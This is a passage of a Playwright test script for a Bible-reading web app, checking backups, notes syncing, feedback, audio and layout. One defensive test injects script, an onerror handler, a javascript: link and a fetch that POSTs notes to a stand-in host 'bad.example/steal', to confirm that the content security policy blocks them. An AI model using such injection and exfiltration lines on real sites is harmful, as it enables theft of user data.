 p.evaluate("()=>{const s=navigator.storage,f=async()=>({quota:20e6,usage:10e6});if(s)Object.getPrototypeOf(s).estimate=f;else Object.defineProperty(navigator,'storage',{value:{estimate:f}})}");give(p,plain);d.get_by_text('may not have room').wait_for();assert d.locator('.pill.pri').inner_text()=='Notes only'
 d.get_by_role('button',name='Notes only').click();restored(p);p.get_by_text(re.compile('Left out: 1 video and 1 book')).wait_for();assert p.evaluate(HAVE)==[0,None,False,1],p.evaluate(HAVE)
 p.get_by_role('button',name='Done',exact=True).click();p.goto(URL);p.locator('.hqc').wait_for();backups(p);give(p,plain);restored(p);assert p.evaluate(HAVE)==FULL;c.close()
 print('A restore asks first: what is inside, everything or notes only, and closing it changes nothing',flush=True)
 # one changed byte: that file is left out and named, the rest comes back
 i=plain.index(b'files/vdqa1')+9000000
 c,p=init(b,fresh=True);p.on('dialog',lambda d:d.accept());backups(p);give(p,plain[:i]+bytes([plain[i]^1])+plain[i+1:]);p.get_by_role('dialog').filter(has_text='wasn\u2019t restored').wait_for(timeout=60000);assert p.evaluate(HAVE)==[0,None,'Grace and peace',1],p.evaluate(HAVE);c.close()
 # no room: nothing changes; without the files, the notes come back and the big parts are not read
 c,p=init(b,fresh=True);p.on('dialog',lambda d:d.accept());backups(p);p.evaluate("()=>{const put=IDBObjectStore.prototype.put;IDBObjectStore.prototype.put=function(v,k){if(v instanceof Blob)throw new DOMException('no space','QuotaExceededError');return put.call(this,v,k)}}")
 give(p,plain);p.get_by_text('This phone is out of space').wait_for(timeout=60000);assert p.evaluate(HAVE)==[0,None,False,0];p.get_by_role('button',name='Restore without them').click();restored(p);p.get_by_text(re.compile('Left out: 1 video and 1 book')).wait_for();assert p.evaluate(HAVE)==[0,None,False,1],p.evaluate(HAVE)
 p.get_by_role('button',name='Done',exact=True).click();p.goto(URL);p.locator('.hqc').wait_for();backups(p);give(p,plain);restored(p);assert p.evaluate(HAVE)==FULL;c.close()
 print('Big backups: zip, lock, damage, repacked, no room, and twice PASS',flush=True)
 # chrome only: the testing tool can't do this in Safari's engine
 # Opening the verse menu must not make the browser style the whole page again: one careless rule in the style sheet did (v348). Counted in elements, so a slow machine changes nothing
 c,p=init(b,'white',390);p.evaluate("__vbApp.goTab('read')");p.locator('.rinf [data-v="3"]').first.wait_for();p.wait_for_function("__vbApp._bl&&__vbApp._bl.length>20");p.wait_for_timeout(1200)
 b.start_tracing(page=p,categories=['devtools.timeline']);p.locator('.rinf [data-v="3"]').first.click();p.locator('.vbar').wait_for();p.wait_for_timeout(500);ev=json.loads(b.stop_tracing())['traceEvents']
 all_n=p.evaluate("document.querySelectorAll('.vb *').length");n=max([e['args'].get('elementCount') or 0 for e in ev if e['name']=='UpdateLayoutTree' and e.get('ph')=='X']);assert 0<n<all_n/3,('restyled',n,'of',all_n)
 # and the marks on names, kept from one redraw to the next, are those a fresh start gives
 same="()=>{const a=__vbApp,f=()=>['vb-ent','vb-entx'].map(k=>[...CSS.highlights.get(k)].map(r=>r.toString()+r.startOffset+r.startContainer.isConnected).sort().join('|')).join('#')+a._bl.map(x=>x.id+x.range.toString()).join('|');const x=f();a._blM=null;a.bibLinks();return x===f()}"
 assert p.evaluate(same)
 for bk,ch,ver in (('Matthew',1,'BSB'),('Genesis',12,'KJV')):
  p.evaluate("([b,c,v])=>{__vbApp.setState({ver:v,sel:null});__vbApp.openPassage(b,c,3)}",[bk,ch,ver]);p.wait_for_timeout(1500);assert p.evaluate(same),bk
 c.close();print('The verse menu restyles',n,'of',all_n,'elements; name marks match a fresh start',flush=True)
 # chrome only ends
 # == part 2
 # Two windows of one person: neither undoes the other's highlights. A full phone says so and saves later.
 c,p=init(b);p2=c.new_page();p2.set_default_timeout(12000);p2.on('pageerror',lambda e:page_errors.append(str(e)))
 def reader(q):
  q.get_by_role('button',name='Read',exact=True).last.click();q.locator('.rtop').wait_for();q.get_by_role('button',name=re.compile('^16For God so loved')).first.wait_for()
 def mark(q,start):
  q.get_by_role('button',name=re.compile('^'+start)).first.dispatch_event('click');q.locator('.vbdot').first.click();q.wait_for_timeout(500);q.keyboard.press('Escape');q.wait_for_timeout(300)
 hl="Object.keys(JSON.parse(localStorage.getItem('verbo-read')).hl)"
 p2.add_init_script("localStorage.setItem('verbo-welcomed','1');");p2.goto(URL,wait_until='domcontentloaded');p2.locator('.hqx .hqc').wait_for();p2.locator('.hqtab').first.wait_for()
 reader(p);reader(p2)
 mark(p2,'17For God did not');assert 'John 3:17' in p2.evaluate(hl),p2.evaluate(hl)
 p.locator('.rscroll').evaluate("e=>{e.scrollTop+=900}");p.wait_for_timeout(600)
 mark(p,'19And this is')
 both=p.evaluate(hl);assert 'John 3:17' in both and 'John 3:19' in both,both
 p.evaluate("""() => { window.__qaQuota=true; const set=Storage.prototype.setItem;Storage.prototype.setItem=function(k,v){if(window.__qaQuota&&k==='verbo-read')throw new DOMException('QA quota','QuotaExceededError');return set.call(this,k,v)}; }""")
 mark(p,'20Everyone who does');p.get_by_text(re.compile('^Not saved yet')).first.wait_for()
 assert 'John 3:20' not in p.evaluate(hl)
 p.evaluate('window.__qaQuota=false');p.wait_for_function(hl+".includes('John 3:20')",timeout=20000)
 print('Two windows keep both highlights; a full phone says so and saves later',flush=True)
 c.close()
 # Without a form nothing of the feedback shows, not even on the Privacy page
 c=b.new_context(viewport={'width':390,'height':844},service_workers='block',reduced_motion='reduce');c.route('**/app.js?*',lambda r:r.fulfill(body=re.sub(r'const FB_FORM = [^\n]*','const FB_FORM = {form:""};',(ROOT/'app.js').read_text(encoding='utf-8')),content_type='text/javascript; charset=utf-8'));p=c.new_page();p.goto(URL);p.wait_for_function("window.__vbApp&&__vbApp.state.notesReady")
 for j in ("__vbApp.setState({overlay:'menu'})","__vbApp.setState({overlay:'settings'})","__vbApp.setState({overlay:null});__vbApp.push('about')","__vbApp.push('privacy')"): p.evaluate(j);p.wait_for_timeout(500);assert 'feedback' not in p.evaluate("document.body.innerText").lower().replace('light tap feedback',''),j
 c.close()
 # About: every source shows, its licence can be read, and the notices that came with fonts and libraries open inside the app
 c,p=init(b);p.evaluate("__vbApp.push('about')");p.locator('.abd').first.wait_for();n=p.evaluate("[document.querySelectorAll('.abfold .abd').length,[...document.querySelectorAll('.ablk a')].filter(a=>!/^https:\\/\\/(creativecommons|opendatacommons|www\\.apache)\\.org\\//.test(a.href)).length]");src=(ROOT/'app.js').read_text(encoding='utf-8');src=src[src.index('const SRCS = ['):src.index('// ---------- notes: quick verse notes')];assert n[0]>=len(re.findall(r"^  \['",src,re.M)) and n[1]==0,n
 for who,word in (('Inter, Literata','EB Garamond'),('Emoji names','Mu-An Chiou'),('3D ark','three.js'),('SCOWL','Kevin Atkinson'),('bsb-align','Lars Gson')):
  r=p.locator('.abd',has_text=who).first;r.locator('summary').click();r.get_by_role('button',name='Read the licence').click();d=p.locator('.sheet[role=dialog]:visible');d.get_by_text(word).first.wait_for();d.get_by_role('button',name='Close').click();d.wait_for(state='hidden')
 print('About: licences open',flush=True);c.close()
 # Letters typed while a redraw finishes are not lost: a redraw is played here by emptying the box between the browser's first notice and the app's
 c,p=init(b);p.locator('.navb',has_text='Search').click();q=p.locator('input[aria-label="Search"]:visible').first;q.click();p.evaluate("addEventListener('input',e=>{if(window.__wipe){window.__wipe=0;e.target.value=''}},true)")
 for i,x in enumerate('grace'): p.evaluate('window.__wipe=1');p.keyboard.type(x);p.wait_for_function("t=>__vbApp.state.query===t",arg='grace'[:i+1])
 assert q.input_value()=='grace';print('Typing is never lost to a redraw',flush=True);c.close()
 # Send feedback: shown first, sent to the form, kept while offline, and no line between Journal entries
 c=b.new_context(viewport={'width':390,'height':844},service_workers='block',reduced_motion='reduce');sent=[];c.route('https://docs.google.com/**',lambda r:(sent.append((r.request.url,r.request.post_data)),r.fulfill(status=200,body='ok'))[1])
 c.route('**/app.js?*',lambda r:r.fulfill(body=re.sub(r'const FB_FORM = [^\n]*','const FB_FORM = {form:"QA",kind:"1",msg:"2",info:"3"};',(ROOT/'app.js').read_text(encoding='utf-8')),content_type='text/javascript; charset=utf-8'))
 p=c.new_page();p.goto(URL);p.wait_for_function("window.__vbApp&&__vbApp.state.notesReady");p.evaluate("()=>new Promise(r=>__vbApp.setState({overlay:'menu',notes:['Secret one','Secret two'].map((x,i)=>({id:'s'+i,kind:'note',title:x,ref:'',book:'Other',tags:[],html:'<p>x</p>',body:'x',createdAt:Date.now(),updatedAt:Date.now()}))},r))")
 p.get_by_role('button',name='Send feedback').click();snd=p.get_by_role('button',name='Send',exact=True);snd.wait_for();assert snd.is_disabled();p.get_by_label('What went wrong?').press_sequentially('It stopped & went back');shown=p.locator('.fbi p').text_content();snd.click();p.get_by_text('Sent. Thank you!').first.wait_for()
 d=__import__('urllib.parse',fromlist=['x']).parse_qs(sent[0][1]);assert sent[0][0].endswith('/e/QA/formResponse') and d['entry.1']==['Problem'] and d['entry.2']==['It stopped & went back'] and d['entry.3'][0].startswith(shown) and 'Secret' not in sent[0][1],sent
 c.set_offline(True);p.evaluate("__vbApp.fbOpen()");p.get_by_role('button',name='Idea',exact=True).click();p.get_by_label('What would make Verbo better?').press_sequentially('More');snd.click();p.get_by_text('It is sent when you have internet').first.wait_for();assert len(sent)==1;c.set_offline(False);p.wait_for_function("!localStorage.getItem('vb-fbq')");assert len(sent)==2 and 'entry.1=Idea' in sent[1][1]
 for v in ('list','cards'): p.evaluate("v=>{__vbApp.goTab('notes');__vbApp.jnGo('nt');__vbApp.jnSetV({v})}",v);p.wait_for_timeout(500);assert p.evaluate("[...document.querySelectorAll('.jnr,.dvrow')].length>1&&[...document.querySelectorAll('.jnr,.dvrow')].every(e=>{const s=getComputedStyle(e);return s.borderTopWidth==='0px'&&s.boxShadow==='none'})"),v
 c.close()
 # Saved Bible audio: a readable copy that matches its checksum is kept, a changed one never is, and an older plain copy is replaced once it is played with internet
 c=b.new_context(viewport={'width':390,'height':844},service_workers='block');au={'x':b'ID3 the right recording','ok':True};asked=[];_crc=lambda:'%08x'%__import__('zlib').crc32(b'ID3 the right recording')
 c.route('https://openbible.com/**',lambda r:r.fulfill(status=200,headers={'content-type':'audio/mpeg'},body=b'plain'));c.route('**/data/audio/crc1.json',lambda r:r.fulfill(json={'H':[_crc()*150]*66,'S':[_crc()*150]*66}))
 c.route('https://archive.org/**',lambda r:(asked.append(r.request.url),r.fulfill(status=200,headers={'access-control-allow-origin':'*'},body=au['x'] if au['ok'] else b'ID3 something else'))[1])
 p=c.new_page();p.goto(URL,wait_until='domcontentloaded');p.wait_for_function("window.__vbApp&&__vbApp.state.notesReady");p.evaluate("__vbApp.openPassage('Titus',2,1)");p.wait_for_function("__vbApp.state.book==='Titus'");KEEP="u=>caches.open('verbo-audio-opq').then(c=>c.match(u)).then(async q=>q?q.type+' '+(await q.text()):'')";TU='https://openbible.com/audio/hays/BSB_56_Tts_002_H.mp3'
 au['ok']=False;p.evaluate("__vbApp.auDownload()");p.wait_for_function("(__vbApp.state.auHave||{})['Titus|2']===true");assert p.evaluate(KEEP,TU)=='opaque '
 au['ok']=True;p.evaluate("__vbApp.auSaved()");p.wait_for_function("u=>__vbApp._auPlain[u]===false",arg=TU);assert p.evaluate(KEEP,TU)=='default ID3 the right recording' and asked[-1]=='https://archive.org/download/cover-to-cover-audio-bsb-hays/TIT_002.mp3',asked
 p.evaluate("__vbApp.mmSave([{u:'https://openbible.com/audio/hays/BSB_19_Psa_119_H.mp3',b:'Psalms',c:119}])");p.wait_for_function("!__vbApp.state.mmG");assert asked[-1].endswith('/PSA_119.mp3') and p.evaluate(KEEP,'https://openbible.com/audio/hays/BSB_19_Psa_119_H.mp3').startswith('default')
 p.evaluate("__vbApp.auPref({nar:'S'})");p.wait_for_function("__vbApp.state.auHave['Titus|2']===false");p.evaluate("__vbApp.auDownload()");p.wait_for_function("__vbApp.state.auHave['Titus|2']===true");assert asked[-1].endswith('/bsb_souer_NT.zip/TIT%2F2.mp3') and p.evaluate(KEEP,'https://openbible.com/audio/souer/BSB_56_Tts_002.mp3').startswith('default'),asked;c.close()
 # Wide screens: every tool of a verse is in view in Study
 c=b.new_context(viewport={'width':1363,'height':936},service_workers='block',reduced_motion='reduce');p=c.new_page();p.goto(URL);p.wait_for_function("window.__vbApp&&__vbApp.state.notesReady");p.evaluate("__vbApp.openPassage('John',3,1)");p.wait_for_timeout(900);p.evaluate("__vbApp.setState({studyV:1,studyScope:'verse',overlay:'study'})");p.get_by_role('toolbar',name='Verse tools').wait_for();p.wait_for_timeout(500)
 r=p.evaluate("()=>{const e=document.querySelector('[aria-label=\"Verse tools\"]'),b=e.getBoundingClientRect();return [e.scrollWidth<=e.clientWidth+1,[...e.querySelectorAll('.chip')].every(x=>x.getBoundingClientRect().right<=b.right),new Set([...e.querySelectorAll('.chip')].map(x=>Math.round(x.getBoundingClientRect().top))).size]}");assert r==[True,True,1],r;c.close()
 # Notes in two windows: an old list never undoes a newer note or brings back a deleted one, and the same note changed twice keeps both
 def twOpen(q,i): q.evaluate("async i=>{const a=__vbApp;a.goTab('notes');await new Promise(r=>setTimeout(r,400));a.push('note',{edit:Object.assign({},a.state.notes.find(n=>n.id===i))})}",i);q.wait_for_function("i=>__vbApp.nedLive()&&__vbApp.state.edit.id===i",arg=i);q.wait_for_timeout(300)
 def twWrite(q,x): q.evaluate("async x=>{const a=__vbApp;a._nedEl.innerHTML='<p>'+x+'</p>';await a.nedSave(false)}",x)
 def twOut(q): q.evaluate("async()=>{await __vbApp.nedSave(true);__vbApp.back()}");q.wait_for_timeout(500)
 def twGot(p): return p.evaluate("()=>new Promise(r=>{const q=indexedDB.open('verbo-lib');q.onsuccess=()=>{const m=q.result.transaction('meta').objectStore('meta'),a=m.get('notes'),t=m.get('ntrash');t.onsuccess=()=>{r([Object.fromEntries(a.result.map(n=>[n.id,n.body])),(t.result||[]).map(n=>n.id)]);q.result.close()}}})")
 for asleep in (False,True):
  c,p=init(b);p.evaluate("()=>new Promise(r=>__vbApp.setState({notes:['A','B','C','D'].map(i=>({id:i,kind:'note',title:i,ref:'',book:'Other',tags:[],html:'<p>old '+i+'</p>',body:'old '+i,createdAt:1e12,updatedAt:1e12}))},r))");p.wait_for_timeout(900)
  p2=c.new_page();p2.set_default_timeout(12000);p2.on('pageerror',lambda e:page_errors.append(str(e)));p2.goto(URL,wait_until='domcontentloaded');p2.wait_for_function("window.__vbApp&&__vbApp.state.notesReady&&__vbApp.state.notes.length===4&&__vbApp._luLoaded");p2.wait_for_timeout(500)
  if asleep: p2.evaluate("()=>{__vbApp._nBC2.onmessage=null}")
  twOpen(p2,'D');twOpen(p,'A');twWrite(p,'new A');twOut(p);p.evaluate("__vbApp.setState({notes:__vbApp.state.notes.filter(n=>n.id!=='C'),ntrash:[Object.assign({},__vbApp.state.notes.find(n=>n.id==='C'),{deletedAt:Date.now()})]})");p.wait_for_timeout(700)
  twOut(p2);twOpen(p2,'B');twWrite(p2,'new B');twOut(p2);g=twGot(p);assert g==[{'A':'new A','B':'new B','D':'old D'},['C']],(asleep,g)
  p.wait_for_function("__vbApp.state.notes.some(n=>n.body==='new B')");p2.wait_for_function("__vbApp.state.notes.length===3&&__vbApp.state.notes.some(n=>n.body==='new A')")
  p.evaluate("()=>{const a=__vbApp;a.setState({notes:a.state.notes.map(n=>n.id==='A'?Object.assign({},n,{body:'A at once',updatedAt:Date.now()}):n)})}");p2.evaluate("()=>{const a=__vbApp;a.setState({notes:a.state.notes.map(n=>n.id==='B'?Object.assign({},n,{body:'B at once',updatedAt:Date.now()}):n)})}");p.wait_for_timeout(900);g=twGot(p);assert g[0]=={'A':'A at once','B':'B at once','D':'old D'},g
  twOpen(p,'D');twOpen(p2,'D');twWrite(p,'left words');twWrite(p2,'right words');p2.get_by_text('That version is kept').first.wait_for();twWrite(p,'left words again');twOut(p);twOut(p2);p.wait_for_timeout(500);g=twGot(p)[0];assert sorted(v for k,v in g.items() if k=='D' or k.startswith('D-c'))==['left words again','right words'] and len(g)==4,g
  # each window has its own unsaved draft: one left by a window that closed comes back, one of a window that is open is left alone
  p.evaluate("()=>{const d=(i,x)=>JSON.stringify({e:{id:i,title:'',kind:'note',book:'Other',ref:'',tags:[]},html:'<p>'+x+'</p>',body:x,at:Date.now()+5000});localStorage.setItem('vb-nd-gone',d('A','draft A'));localStorage.setItem('verbo-ned-draft',d('E','draft E'));localStorage.setItem(sessionStorage.getItem('vb-nd'),d('B','not yet'))}")
  p2.reload(wait_until='domcontentloaded');p2.wait_for_function("window.__vbApp&&__vbApp.state.notesReady&&__vbApp._luLoaded");p2.wait_for_timeout(500);g=twGot(p)[0];assert (g['A'],g['E'],g['B'])==('draft A','draft E','B at once'),g;assert p.evaluate("[Object.keys(localStorage).filter(k=>/vb-nd-gone|ned-draft/.test(k)).length,!!localStorage.getItem(sessionStorage.getItem('vb-nd'))].join()")=='0,true'
  c.close()
 print('Notes in two windows: nothing undone, nothing back from the bin, both versions kept, own drafts',flush=True)
 # Lists open the bottom drawer first (drawers.py). GitHub runs those beside this file; on its own, this file runs everything.
 if '--without-drawers' not in sys.argv: drawers.run(b)
 # Each book shows its Hebrew or Greek name, the passage field finds a book by it, and the speaker says it.
 c=b.new_context(viewport={'width':390,'height':844},timezone_id='Asia/Manila',service_workers='block');p=c.new_page();p.set_default_timeout(20000);p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.add_init_script("window.__said=[];SpeechSynthesis.prototype.speak=u=>__said.push(u.text+'|'+u.lang);SpeechSynthesis.prototype.getVoices=()=>[];localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded');p.locator('.hqc').get_by_role('button',name=re.compile('^(Start|Continue)$')).click();p.locator('.rtop').wait_for()
 p.locator('.rtop button[aria-label*="go to a chapter"]').first.click();d=p.locator('.sheet[aria-label="Go to passage"]');d.wait_for();q=d.locator('.pqf')
 for typed,book,line in (('Bereshit','Genesis','Hebrew: “In the beginning”'),('tehillim','Psalms','Hebrew: “Praises”'),('kata ioannen','John','Greek: “According to John”'),('apokal','Revelation','Greek: “Revelation of John”'),('בראשית','Genesis','Hebrew: “In the beginning”'),('1 sam','1 Samuel','Hebrew: a man’s name, first book')):
  q.fill(typed);t=d.locator('.bgk[data-bk="%s"]'%book);t.wait_for();assert d.locator('.bgk').count()==1,(typed,d.locator('.bgk').all_inner_texts())
  if t.get_attribute('aria-expanded')!='true': t.click()
  d.locator('.bko small',has_text=line).wait_for()
 assert d.locator('.bgab').evaluate("e=>{const r=e.getBoundingClientRect(),a=e.querySelector('svg').getBoundingClientRect();return r.right-a.right<20&&getComputedStyle(e).paddingLeft==='14px'}"),'the About row lost its spacing'
 d.get_by_role('button',name='Hear Shemuel Alef',exact=True).click();assert p.evaluate("__said.pop().endsWith('|he-IL')")
 d.locator('.bgab').click();p.locator('.bkoc:visible',has_text='Shemuel Alef').wait_for();print('Hebrew and Greek book names PASS',flush=True)
 c.close()
 # Listen: each reader has measured verse times, and the verse changes right where that reader begins it.
 FAKE_AUDIO="""window.__a=[];window.Audio=class extends EventTarget{constructor(){super();this.t=0;this.paused=true;this.duration=600;this.readyState=0;this.playbackRate=1;this._s='';__a.push(this)}
  get src(){return this._s}set src(v){this._s=v;this.t=0;this.readyState=4;setTimeout(()=>this.dispatchEvent(new Event('loadedmetadata')),20)}get currentTime(){return this.t}set currentTime(v){this.t=v}
  getAttribute(){return this._s}load(){}pause(){this.paused=true;this.dispatchEvent(new Event('pause'))}play(){this.paused=false;this.dispatchEvent(new Event('play'));this.dispatchEvent(new Event('playing'));return Promise.resolve()}};"""
 for nar,folder in (('H','hays'),('S','souer'),('G','gilbert')):
  c=b.new_context(viewport={'width':390,'height':844},timezone_id='Asia/Manila',service_workers='block');p=c.new_page();p.set_default_timeout(20000);p.on('pageerror',lambda e:page_errors.append(str(e)))
  p.add_init_script(FAKE_AUDIO+"localStorage.setItem('verbo-welcomed','1');localStorage.setItem('verbo-audio',JSON.stringify({nar:'%s'}));"%nar)
  with p.expect_response(lambda r:r.url.endswith('/data/audio/%s42.json'%nar.lower())):
   p.goto(URL,wait_until='domcontentloaded');p.locator('.hqc').get_by_role('button',name=re.compile('^(Start|Continue)$')).click();p.locator('.rtop').wait_for();p.get_by_role('button',name='Read aloud').first.click()
  p.wait_for_function("window.__a.length&&!__a[0].paused");p.wait_for_timeout(400);assert '/'+folder+'/' in p.evaluate("__a[0].src")
  T=json.loads((ROOT/('data/audio/%s42.json'%nar.lower())).read_text())['1'];assert len(T)==51 and T==sorted(T)
  for v in (2,18,29,51):
   for t,want in ((T[v-1]/10-.3,v-1),(T[v-1]/10+.1,v)):
    p.evaluate("t=>{__a[0].t=t;__a[0].dispatchEvent(new Event('timeupdate'))}",t);p.wait_for_function("w=>navigator.mediaSession.metadata&&navigator.mediaSession.metadata.title==='John 1:'+w",arg=want)
  if nar=='G':
   p.locator('.rtop button[aria-label*="go to a chapter"]').first.click();p.locator('.sheet[aria-label="Go to passage"] .pqf').fill('Judges 17');p.get_by_role('button',name='Go to Judges 17').click()
   p.wait_for_function("__a[0].src.includes('/hays/BSB_07_Jdg_017_H')");p.get_by_text('has the wrong chapter. Playing Hays').wait_for()
  c.close()
 print('Listen follows each reader at the measured times PASS',flush=True)
 # The policy lets the app work, and stops code or connections slipped into the page.
 assert not csp_hits,csp_hits[:5]
 c=b.new_context(viewport={'width':390,'height':844},timezone_id='Asia/Manila',service_workers='block');p=c.new_page();p.set_default_timeout(20000);asked=[];p.on('request',lambda r:asked.append(r) if 'bad.example' in r.url else None)
 p.add_init_script("localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded');p.locator('.hqc').wait_for()
 r=p.evaluate("""async()=>{window.__bad=0;const d=document.createElement('div');document.body.append(d);d.innerHTML='<img src="data:,x" onerror="window.__bad++"><img src="https://bad.example/i.png?x=1"><a id="xj" href="javascript:window.__bad++">x</a><iframe src="https://bad.example/f"></iframe>';
  const s=document.createElement('script');s.textContent='window.__bad++';document.body.append(s);const t=document.createElement('script');t.src='https://bad.example/a.js';document.body.append(t);d.querySelector('#xj').click();
  let sent=true;try{await fetch('https://bad.example/steal',{method:'POST',body:'notes'})}catch(e){sent=false}
  await new Promise(r=>setTimeout(r,600));d.remove();return [window.__bad,sent]}""")
 assert r==[0,False],r;asked=[(u.url,u.failure) for u in asked];assert all('csp' in str(w).lower() for _,w in asked),asked;print('Content security policy stops slipped-in code and connections PASS',flush=True)
 csp_hits.clear();c.close()
 # The Study drawer still opens with one tap, at its usual height and motion.
 c=b.new_context(viewport={'width':390,'height':844},timezone_id='Asia/Manila',service_workers='block');p=c.new_page();p.set_default_timeout(20000);p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.add_init_script("localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded');p.locator('.hqc').get_by_role('button',name=re.compile('^(Start|Continue)$')).click();p.locator('.rtop').wait_for()
 p.locator('.reader-scroll [data-v], [data-v]:visible').nth(2).click();p.locator('.act:visible',has_text='Study').click();d=p.locator('.sheet[aria-label=Study]:visible');d.wait_for()
 assert d.evaluate("e=>[getComputedStyle(e).animationName,getComputedStyle(e).animationDuration]")==['vbrise','0.32s'];p.wait_for_timeout(500);assert abs(d.bounding_box()['height']-844*.88)<3
 p.go_back();d.wait_for(state='hidden');p.locator('.rtop').wait_for();print('The Study drawer opens with one tap',flush=True)
 c.close()
 # A mouse can't swipe: on wide screens every Library filter is in view.
 for w,h in ((768,1024),(1280,800)):
  c=b.new_context(viewport={'width':w,'height':h},service_workers='block');p=c.new_page();p.on('pageerror',lambda e:page_errors.append(str(e)));p.add_init_script("localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded')
  p.locator('button:visible',has_text='Library').first.click();p.locator('.libpin .chip',has_text='Saved').wait_for()
  cut=p.evaluate("()=>{const r=document.querySelector('.libpin .chips').getBoundingClientRect();return [...document.querySelectorAll('.libpin .chip')].filter(e=>{const q=e.getBoundingClientRect();return q.right>r.right+1||q.left<r.left-1}).map(e=>e.innerText)}");assert not cut,(w,cut);c.close()
 for w,h in ((768,1024),(1280,800)):
  c=b.new_context(viewport={'width':w,'height':h},service_workers='block');p=c.new_page();p.on('pageerror',lambda e:page_errors.append(str(e)));p.add_init_script("localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded')
  p.locator('button:visible',has_text='Search').first.click();p.locator('input:visible').first.fill('bread');p.locator('.srtop .chip',has_text='Commentary').wait_for();p.wait_for_timeout(1200)
  r=p.evaluate("()=>{const R=q=>document.querySelector(q).getBoundingClientRect(),r=R('.srtop .chips'),g=R('.gsug');return [[...document.querySelectorAll('.srtop .chip')].filter(e=>e.getBoundingClientRect().right>r.right+1).length,g.top>=r.bottom,g.bottom<=innerHeight]}");assert r==[0,True,True],(w,r);c.close()
 print('Library and Search filters all in view on wide screens',flush=True)
 # A verse that ends a speech has one closing mark: the verse of the day on this date is Joshua 1:9.
 c=b.new_context(viewport={'width':390,'height':844},timezone_id='Asia/Manila',service_workers='block');p=c.new_page();p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.clock.set_fixed_time(datetime(2026,12,27,4,tzinfo=timezone.utc));p.add_init_script("localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded')
 v=p.locator('.hqvq');v.get_by_text('strong and courageous').wait_for();x=v.evaluate("e=>e.firstChild.textContent");assert x.startswith('“Have') and x.endswith('go.”') and '””' not in x,x
 print('Quotation marks around a verse',flush=True);c.close()
 # The question of the day stays open after the answer, through a held key and a restart, until Done.
 c=b.new_context(viewport={'width':390,'height':844},service_workers='block');p=c.new_page();p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.add_init_script("localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded')
 row=p.locator('button.hqli:visible',has_text='Trivia');title=p.locator('.pg-title:visible',has_text='Question of the day');done=p.locator('.tqnx:visible');opts="()=>[...document.querySelectorAll('.tvo button')].map(e=>e.className+'|'+e.innerText)"
 row.click();title.wait_for();p.locator('.tvo button').nth(1).focus();p.keyboard.down('Enter');p.wait_for_timeout(150);p.keyboard.down('Enter');p.wait_for_timeout(600);p.keyboard.down('Enter');p.keyboard.up('Enter')
 p.wait_for_timeout(400);assert title.is_visible() and done.is_visible();was=p.evaluate(opts);score=p.evaluate("JSON.parse(localStorage.getItem('verbo-triv')).n")
 p.reload(wait_until='domcontentloaded');title.wait_for();done.wait_for();assert p.evaluate(opts)==was
 done.click();title.wait_for(state='hidden');row.wait_for();assert 'Question of the day' not in row.inner_text()
 row.click();title.wait_for();assert p.evaluate(opts)==was and p.evaluate("JSON.parse(localStorage.getItem('verbo-triv')).n")==score==1
 done.click();title.wait_for(state='hidden');p.wait_for_timeout(900);p.reload(wait_until='domcontentloaded');row.wait_for();p.wait_for_timeout(1500);assert not title.is_visible()
 print('Question of the day stays until Done',flush=True);c.close()
 # chrome only: the testing tool can't do this in Safari's engine
 # Run with the real service worker, not an interception or mock. Read an
 # actual locally-cached chapter after going offline and reload the app.
 c=b.new_context(viewport={'width':390,'height':844},timezone_id='Asia/Manila',service_workers='allow')
 p=c.new_page()
 p.clock.set_fixed_time(FIXED_DATE)
 p.add_init_script("localStorage.setItem('verbo-theme','dark');localStorage.setItem('verbo-welcomed','1');")
 p.goto(URL,wait_until='domcontentloaded'); p.locator('.hqc').wait_for()
 p.wait_for_function("navigator.serviceWorker.controller !== null",timeout=60000)
 p.wait_for_function("""async () => Boolean(await caches.match(new URL('data/bsb/42.json', location.href)))""",timeout=90000)
 c.set_offline(True)
 p.reload(wait_until='domcontentloaded')
 p.locator('.hqc').get_by_role('button',name='Start',exact=True).click()
 p.locator('.rtop').wait_for(timeout=15000)
 p.get_by_text('In the beginning was the Word',exact=False).first.wait_for(timeout=15000)
 print('Actual service-worker cache: reload and read John 1 offline PASS',flush=True)
 c.close()
 # chrome only ends
 # section titles in the language of the Bible, and a memory verse that changes Bible
 c=b.new_context(viewport={'width':390,'height':844},service_workers='block',reduced_motion='reduce');p=c.new_page();p.set_default_timeout(12000);p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.add_init_script("""localStorage.setItem('verbo-welcomed','1');if(!localStorage.getItem('qa')){localStorage.setItem('qa','1');localStorage.setItem('verbo-me','{"ver":"ASD"}');localStorage.setItem('verbo-read','{"book":"Joshua","ch":3,"v":1}');localStorage.setItem('verbo-mem','[{"id":"m1","b":"John","c":3,"v":16,"v2":16,"ver":"BSB","tx":"For God so loved the world","at":1,"s":2,"due":"2026-01-01","last":"2025-12-20","up":1}]')}""")
 p.goto(URL,wait_until='domcontentloaded');p.get_by_role('button',name='Read',exact=True).last.click();p.locator('h2[data-v="1"]',has_text='Tumawid ang mga Israelita sa Jordan').first.wait_for()
 p.get_by_role('button',name='Reading options').click();p.get_by_role('radio',name=re.compile('^Compare')).click();p.get_by_role('button',name=re.compile('^Right version')).click();p.locator('.sheet button.row',has_text='BSB').first.click()
 p.locator('.cmh',has_text='Tumawid ang mga Israelita sa Jordan').filter(has_text='Crossing the Jordan').first.wait_for()
 p.get_by_role('button',name='Library',exact=True).last.click();p.get_by_text(re.compile('^Memor')).first.click();p.get_by_text(re.compile('^John 3:16')).first.click()
 p.locator('.hd:visible .rver').click();p.locator('.sheet button.row',has_text='KJV').first.click();p.wait_for_function("(x=>x.ver==='KJV'&&/only begotten/.test(x.tx)&&x.s===2)(JSON.parse(localStorage.getItem('verbo-mem'))[0])")
 p.get_by_role('button',name='Undo').click();p.wait_for_function("(x=>x.ver==='BSB'&&x.tx==='For God so loved the world')(JSON.parse(localStorage.getItem('verbo-mem'))[0])")
